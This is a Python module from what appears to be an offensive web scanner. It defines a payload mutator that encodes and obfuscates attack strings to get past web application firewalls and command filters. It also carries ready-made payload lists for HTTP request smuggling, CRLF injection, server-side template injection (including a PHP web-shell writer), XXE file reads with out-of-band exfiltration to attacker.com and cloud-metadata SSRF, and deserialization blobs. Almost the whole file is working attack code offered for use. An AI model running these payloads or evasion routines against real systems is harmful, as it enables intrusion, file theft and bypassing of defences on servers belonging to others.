"""
Standard Payload Mutator - Encoding Module

Author: V-8 Security Research Team
"""

import logging
import base64
import urllib.parse
from typing import List, Optional
import random

logger = logging.getLogger(__name__)


class StandardPayloadMutator:
    """
    Standard payload mutation with revolutionary techniques.
    
    Features:
    - Unicode escaping (\\u003c)
    - HTML entity mixing (&#x3c;, &#60;, &lt;)
    - Double encoding
    - Null byte injection
    - Comment injection
    - OOB + Encoding combinations
    - Polyglot payloads
    - Chunked encoding
    """
    
    @staticmethod
    def unicode_escape(payload: str) -> str:
        """
        Unicode escape payload.
        
        Example: < becomes \\u003c
        """
        result = []
        for char in payload:
            if char in '<>"\'&':
                result.append(f"\\u{ord(char):04x}")
            else:
                result.append(char)
        return ''.join(result)
    
    @staticmethod
    def html_entity_mix(payload: str, mix_types: bool = True) -> str:
        """
        Mix HTML entity encodings.
        
        Example: < becomes random choice of:
        - &#x3c; (hex)
        - &#60; (decimal)
        - &lt; (named)
        
        Args:
            payload: Payload to encode
            mix_types: Randomly mix different entity types
        """
        entity_map = {
            '<': ['&#x3c;', '&#60;', '&lt;'],
            '>': ['&#x3e;', '&#62;', '&gt;'],
            '"': ['&#x22;', '&#34;', '&quot;'],
            "'": ['&#x27;', '&#39;', '&apos;'],
            '&': ['&#x26;', '&#38;', '&amp;']
        }
        
        result = []
        for char in payload:
            if char in entity_map:
                if mix_types:
                    # Randomly choose encoding type
                    result.append(random.choice(entity_map[char]))
                else:
                    # Always use hex
                    result.append(entity_map[char][0])
            else:
                result.append(char)
        
        return ''.join(result)
    
    @staticmethod
    def double_encode(payload: str) -> str:
        """
        Double URL encode payload.
        
        Example: ' becomes %27 becomes %2527
        """
        first_encode = urllib.parse.quote(payload, safe='')
        second_encode = urllib.parse.quote(first_encode, safe='')
        return second_encode
    
    # Feature: Triple URL Encoding (bypasses WAFs that decode twice)
    @staticmethod
    def triple_encode(payload: str) -> str:
        """
        Triple URL encode payload for aggressive WAF bypass.
        
        Example: ' becomes %27 -> %2527 -> %252527
        """
        first = urllib.parse.quote(payload, safe='')
        second = urllib.parse.quote(first, safe='')
        third = urllib.parse.quote(second, safe='')
        return third
    
    # Feature: Wildcard Command Obfuscation (bypasses command blacklists)
    @staticmethod
    def wildcard_rce(command: str) -> str:
        """
        Convert command to wildcard obfuscated version.
        
        Examples:
            /bin/cat /etc/passwd  -> /???/??t /???/??ss??
            /usr/bin/ping         -> /???/???/p?ng
            whoami                -> w?o?m?
        """
        # Common command mappings
        wildcard_map = {
            '/bin/cat': '/???/??t',
            '/etc/passwd': '/???/??ss??',
            '/etc/shadow': '/???/s??d??',
            '/bin/id': '/???/i?',
            '/usr/bin/id': '/???/???/i?',
            '/bin/whoami': '/???/w??am?',
            '/usr/bin/whoami': '/???/???/w??am?',
            '/bin/ping': '/???/p?ng',
            '/usr/bin/ping': '/???/???/p?ng',
            '/bin/ls': '/???/l?',
            '/bin/bash': '/???/b?sh',
            '/bin/sh': '/???/s?',
            'cat': '??t',
            'id': 'i?',
            'whoami': 'w?o?m?',
            'ping': 'p?ng',
            'ls': 'l?',
        }
        
        result = command
        for orig, wildcard in wildcard_map.items():
            result = result.replace(orig, wildcard)
        return result
    
    # Feature: Windows Environment Variable Bypass
    @staticmethod
    def windows_env_bypass(command: str) -> str:
        """
        Use Windows environment variable substrings to bypass filters.
        
        Example: 
            cmd -> %COMSPEC:~0,1%%COMSPEC:~-1,1%d
            whoami -> %COMSPEC:~-5,1%%COMSPEC:~-8,1%oami (complex)
        
        Simpler approach: Use %COMSPEC% expansion tricks
        """
        # Simple bypass: use CMD /c with tricks
        bypasses = [
            f"c^m^d /c {command}",                     # Caret insertion
            f"cm%PATHEXT:~0,1% /c {command}",          # Env var substring
            f"pow%PATHEXT:~0,1%rsh%PATHEXT:~0,1%ll -c \"{command}\"",  # PowerShell
            f"c\"\"md /c {command}",                   # Empty quotes
            f"c''md /c {command}",                     # Empty single quotes (batch)
        ]
        return random.choice(bypasses)
    
    @staticmethod
    def null_byte_injection(payload: str, positions: Optional[List[int]] = None) -> str:
        """
        Inject null bytes at strategic positions.
        
        Example: SELECT becomes SEL%00ECT
        
        Args:
            payload: Payload to mutate
            positions: Specific positions to inject (None = random)
        """
        if not positions:
            # Inject at 2-3 random positions
            positions = random.sample(range(1, len(payload)), min(3, len(payload) - 1))
        
        result = list(payload)
        offset = 0
        
        for pos in sorted(positions):
            result.insert(pos + offset, '%00')
            offset += 1
        
        return ''.join(result)
    
    @staticmethod
    def comment_injection(payload: str, comment_style: str = 'sql') -> str:
        """
        Inject comments to break signatures.
        
        Styles:
        - sql: /* comment */
        - html: <!-- comment -->
        - multiline: Mix of both
        
        Example: SELECT FROM becomes SE/**/LECT/**/FROM
        """
        if comment_style == 'sql':
            comment = '/**/'
        elif comment_style == 'html':
            comment = '<!-->'
        else:
            comment = random.choice(['/**/', '<!-->', '/**/'])
        
        # Split on spaces and inject comments
        words = payload.split(' ')
        result = []
        
        for word in words:
            if len(word) > 3:
                # Inject in middle of word
                mid = len(word) // 2
                result.append(word[:mid] + comment + word[mid:])
            else:
                result.append(word)
        
        return ' '.join(result)
    
    @staticmethod
    def oob_with_encoding(payload: str, oob_domain: str = "burpcollaborator.net") -> str:
        """
        Combine OOB with encoding.
        
        Example: ' UNION SELECT load_file('\\\\attacker.com\\a') 
        becomes encoded with Unicode/HTML entities.
        """
        # Build OOB payload
        oob_payload = f"{payload} UNION SELECT load_file('\\\\\\\\{oob_domain}\\\\x')"
        
        # Encode with Unicode
        return StandardPayloadMutator.unicode_escape(oob_payload)
    
    @staticmethod
    def polyglot_sqli_xss(base: str) -> str:
        """
        Create polyglot that works for both SQLi and XSS.
        
        Example: '"><script>alert(1)</script> OR 1=1--
        """
        return f"'\"><script>alert(1)</script> OR {base}--"
    
    @staticmethod
    def chunked_encoding(payload: str, chunk_size: int = 4) -> str:
        """
        Encode payload with HTTP chunked transfer encoding.
        
        Example:
        4\\r\\n
        test\\r\\n
        3\\r\\n
        abc\\r\\n
        0\\r\\n\\r\\n
        """
        chunks = []
        for i in range(0, len(payload), chunk_size):
            chunk = payload[i:i+chunk_size]
            chunks.append(f"{len(chunk):x}\\r\\n{chunk}\\r\\n")
        
        chunks.append("0\\r\\n\\r\\n")
        return ''.join(chunks)
    
    @staticmethod
    def case_swapping(payload: str) -> str:
        """
        Randomly swap case to evade case-sensitive WAFs.
        
        Example: SELECT becomes SeLeCt
        """
        result = []
        for char in payload:
            if random.random() > 0.5:
                result.append(char.upper())
            else:
                result.append(char.lower())
        return ''.join(result)
    
    @staticmethod
    def generate_mutations(payload: str, count: int = 10) -> List[str]:
        """
        Generate multiple mutations of a payload.
        
        Returns list of mutated payloads using different techniques.
        """
        mutations = [payload]  # Original
        
        techniques = [
            StandardPayloadMutator.unicode_escape,
            StandardPayloadMutator.html_entity_mix,
            StandardPayloadMutator.double_encode,
            lambda p: StandardPayloadMutator.null_byte_injection(p),
            lambda p: StandardPayloadMutator.comment_injection(p),
            StandardPayloadMutator.case_swapping,
        ]
        
        # Apply each technique
        for technique in techniques:
            try:
                mutated = technique(payload)
                if mutated not in mutations:
                    mutations.append(mutated)
            except Exception as e:
                logger.debug(f"[Mutator] Technique failed: {e}")
        
        # Combine techniques (advanced)
        try:
            # Unicode + HTML entities
            combined1 = StandardPayloadMutator.html_entity_mix(
                StandardPayloadMutator.unicode_escape(payload)
            )
            mutations.append(combined1)
        except Exception as e:
            logger.debug(f"[Mutator] Combined HTML/Unicode failed: {e}")
        
        try:
            # Case swap + comment injection
            combined2 = StandardPayloadMutator.comment_injection(
                StandardPayloadMutator.case_swapping(payload)
           )
            mutations.append(combined2)
        except Exception as e:
            logger.debug(f"[Mutator] Helper mutation failed: {e}")
        
        # Limit to requested count
        return mutations[:count]
    
    # ====================================================
    # ADVANCED ATTACK METHODS
    # ====================================================
    
    @staticmethod
    def http_request_smuggling() -> List[str]:
        """
        Generate HTTP Request Smuggling payloads.
        
        These exploit differences between frontend/backend parsing.
        CL.TE = Content-Length vs Transfer-Encoding
        TE.CL = Transfer-Encoding vs Content-Length
        """
        smuggling_payloads = [
            # CL.TE Smuggling
            "POST / HTTP/1.1\r\nHost: target.com\r\nContent-Length: 13\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nSMUGGLED",
            
            # TE.CL Smuggling
            "POST / HTTP/1.1\r\nHost: target.com\r\nContent-Length: 3\r\nTransfer-Encoding: chunked\r\n\r\n8\r\nSMUGGLED\r\n0\r\n\r\n",
            
            # TE.TE Obfuscation (confuse WAF)
            "Transfer-Encoding: chunked\r\nTransfer-Encoding: x",
            "Transfer-Encoding : chunked",
            "Transfer-Encoding: chunked\r\nTransfer-encoding: x",
            "Transfer-Encoding: xchunked",
            "Transfer-Encoding: chunked\r\n\r\n",
            " Transfer-Encoding: chunked",
        ]
        return smuggling_payloads
    
    @staticmethod
    def crlf_injection(payload: str = "") -> List[str]:
        """
        Generate CRLF Injection payloads for header manipulation.
        
        Can be used for:
        - HTTP Response Splitting
        - Header Injection
        - XSS via headers
        """
        crlf_payloads = [
            # Basic CRLF
            f"%0d%0aX-Injected: true{payload}",
            f"%0d%0a%0d%0a<script>alert(1)</script>",
            f"\r\nX-Injected: true",
            f"%0aX-Injected: true",
            f"%0dX-Injected: true",
            
            # Double URL encoded
            f"%250d%250aX-Injected: true",
            
            # Unicode CRLF
            f"%E5%98%8A%E5%98%8DX-Injected: true",  # UTF-8 encoded CRLF
            
            # Set-Cookie injection
            f"%0d%0aSet-Cookie: hacked=true",
            
            # Response Splitting (full response)
            f"%0d%0a%0d%0aHTTP/1.1 200 OK%0d%0aContent-Type: text/html%0d%0a%0d%0a<h1>HACKED</h1>",
        ]
        return crlf_payloads
    
    @staticmethod
    def ssti_payloads() -> List[str]:
        """
        Server-Side Template Injection payloads for various engines.
        
        Targets: Jinja2, Twig, Freemarker, Velocity, Smarty, Mako, ERB
        """
        ssti_payloads = [
            # Jinja2 / Flask (Python)
            "{{7*7}}",
            "{{config}}",
            "{{self.__class__.__mro__[2].__subclasses__()}}",
            "{{''.__class__.__mro__[2].__subclasses__()[40]('/etc/passwd').read()}}",
            "{{config.items()}}",
            "{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}",
            
            # Twig (PHP)
            "{{7*'7'}}",
            "{{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('id')}}",
            "{{['id']|filter('system')}}",
            
            # Freemarker (Java)
            "${7*7}",
            "<#assign ex=\"freemarker.template.utility.Execute\"?new()>${ex(\"id\")}",
            "${\"freemarker.template.utility.Execute\"?new()(\"id\")}",
            
            # Velocity (Java)
            "#set($str=$class.inspect(\"java.lang.String\").type)",
            "#set($chr=$class.inspect(\"java.lang.Character\").type)",
            "#set($ex=$class.inspect(\"java.lang.Runtime\").type.getRuntime().exec(\"id\"))",
            
            # Smarty (PHP)
            "{php}echo `id`;{/php}",
            "{system('id')}",
            "{Smarty_Internal_Write_File::writeFile($SCRIPT_NAME,\"<?php passthru($_GET['c']); ?>\",self::clearConfig())}",
            
            # Mako (Python)
            "${self.module.cache.util.os.popen('id').read()}",
            "<%import os; x=os.popen('id').read()%>${x}",
            
            # ERB (Ruby)
            "<%= 7*7 %>",
            "<%= system('id') %>",
            "<%= `id` %>",
            
            # Pebble (Java)
            "{{ variable.getClass().forName('java.lang.Runtime').getRuntime().exec('id') }}",
            
            # Thymeleaf (Java)
            "${T(java.lang.Runtime).getRuntime().exec('id')}",
        ]
        return ssti_payloads
    
    @staticmethod
    def xxe_payloads() -> List[str]:
        """
        XML External Entity Injection payloads.
        
        Can read files, SSRF, DoS.
        """
        xxe_payloads = [
            # Basic file read
            '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
            
            # Windows file read
            '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]><foo>&xxe;</foo>',
            
            # SSRF via XXE
            '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]><foo>&xxe;</foo>',
            
            # Blind XXE (OOB exfil)
            '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://attacker.com/evil.dtd">%xxe;]>',
            
            # Parameter entity XXE
            '<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "file:///etc/passwd"><!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM \'http://attacker.com/?d=%xxe;\'>">%eval;%exfil;]>',
            
            # XInclude
            '<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></foo>',
            
            # SVG XXE
            '<?xml version="1.0"?><!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><svg>&xxe;</svg>',
            
            # Excel XXE (via XLSX)
            '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><Relationships>&xxe;</Relationships>',
        ]
        return xxe_payloads
    
    @staticmethod
    def deserialization_payloads() -> List[str]:
        """
        Deserialization attack payloads.
        
        Targets: Java, PHP, Python, .NET
        """
        deser_payloads = [
            # Java (ysoserial-like indicators)
            "rO0ABXNyABFqYXZhLnV0",  # Base64 Java serialized object header
            "H4sIAAAAAAAAAJ",       # Gzip + Java serialized
            
            # PHP Object Injection
            'O:8:"stdClass":0:{}',
            'a:2:{i:0;s:4:"test";i:1;s:4:"data";}',
            'O:7:"Example":1:{s:4:"file";s:11:"/etc/passwd";}',
            
            # Python Pickle
            "gASVCgAAAAAAAACMBXBvc2l4lIwGc3lzdGVtlJOUjAJpZJSFlFKULg==",  # pickle of os.system('id')
            
            # .NET ViewState (indicator)
            "/wEPDwUKMTI=",
            
            # Ruby Marshal
            "\x04\x08o:\x0bExample\x06:\x0b@valuei\x06",
        ]
        return deser_payloads
    
    @staticmethod
    def generate_legendary_mutations(
        payload: str, 
        count: int = 50,
        context: str = "generic"
    ) -> List[str]:
        """
        Context-Aware Mutation Generator.
        
        SENIOR FIX: Removed blind payload mixing that was causing WAF detection.
        Mutations now respect the attack context.
        
        Args:
            payload: Base payload to mutate
            count: Maximum number of mutations to generate
            context: Attack context - "sqli", "xss", "rce", "xxe", or "generic"
        """
        mutations = [payload]
        
        # Context-appropriate techniques only
        encoding_techniques = [
            StandardPayloadMutator.unicode_escape,
            StandardPayloadMutator.html_entity_mix,
            StandardPayloadMutator.double_encode,
            StandardPayloadMutator.case_swapping,
        ]
        
        # Add context-specific techniques
        if context in ("sqli", "generic"):
            encoding_techniques.append(
                lambda p: StandardPayloadMutator.comment_injection(p, 'sql')
            )
            encoding_techniques.append(
                lambda p: StandardPayloadMutator.null_byte_injection(p)
            )
        
        if context in ("xss", "generic"):
            encoding_techniques.append(
                lambda p: StandardPayloadMutator.comment_injection(p, 'html')
            )
        
        if context in ("rce", "generic"):
            encoding_techniques.append(StandardPayloadMutator.wildcard_rce)
            encoding_techniques.append(StandardPayloadMutator.windows_env_bypass)
        
        # Apply context-appropriate techniques
        for technique in encoding_techniques:
            try:
                mutated = technique(payload)
                if mutated and mutated not in mutations:
                    mutations.append(mutated)
            except Exception:
                pass
        
        # Multi-layer encoding (universal - helps bypass most WAFs)
        try:
            layer1 = StandardPayloadMutator.double_encode(payload)
            layer2 = StandardPayloadMutator.unicode_escape(layer1)
            mutations.extend([layer1, layer2])
        except Exception:
            pass
        
        # NOTE: Removed blind SSTI/XXE/CRLF injection!
        # Those should be generated by their own scanners, not mixed here.
        # This was causing WAF detection and masking real vulnerabilities.
        
        return mutations[:count]


__all__ = ['StandardPayloadMutator']
__version__ = '3.0.0'
